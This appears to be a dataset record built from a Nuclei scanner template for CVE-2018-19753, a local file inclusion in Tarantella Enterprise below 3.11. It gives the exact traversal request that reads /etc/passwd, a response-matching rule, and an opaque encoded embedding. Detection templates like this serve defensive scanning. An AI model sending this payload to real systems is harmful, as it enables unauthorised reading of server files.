# Slot: e4cd9ee139aa7f5a
## Domain
security/nuclei/high

## Invariant
Tarantella Enterprise <3.11 - Local File Inclusion

## Context
tags: cve, cve2018, packetstorm, seclists, tarantella, lfi, oracle, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2018/CVE-2018-19753.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/tarantella/cgi-bin/secure/ttawlogin.cgi/?action=start&pg=../../../../../../../../../../../../../../../etc/passwd']

## Gate
- regex part=body values=['root:[x*]:0:0'] cond=or
- status part=body values=[200] cond=or

## Embedding
7uEF9h/u+g33BgoA/f4BAPcNBf4KAA4G+Q7/8AHMB/PzAggI+f74FAgK9hHl5wgJDQUJ//IL+/IRCvQOCxHTGAIF/AL5BOYMAy0YCAj/7vX3/vz7+wgFFg38BPcR+vYCCvjyf+b4+QQWCfbvAAEMCArpEfEC+/wT/fwM+hEHBhoMDQEHAP0E/Pv3CgMA9/7vFBfoE/Tm8xTmCvP+CxDpDwv+/yz52PsXB/3yBfrs8vkBBv8M7wXyCfH5/P3z+OT6BQQP+hDtA/EuFg4c3vn/6QfyAgUIEe4KAQoe/PcK8KEC+fPs8vsK8/wQDv7w9gMR/fkN8fHf/gn6KwkQ6wMNA+oJBAEdAwz7+gDmBekJ+Bb+/ggBEQ/v7gQCAwIE+/4OBAL0HvD8Gf/v9wICAAkED/8M/vMP9QEYBvzz7PsZA6UBFvv0+Q3n6f0NBfnq+BEXDxru+gA/EvkK8wwGC/YA/AMB/ggOBPrp/+f9/+329goB/fv2/wsUA+j5EBHjBA/z

## Metadata
- source: marked
- severity: high
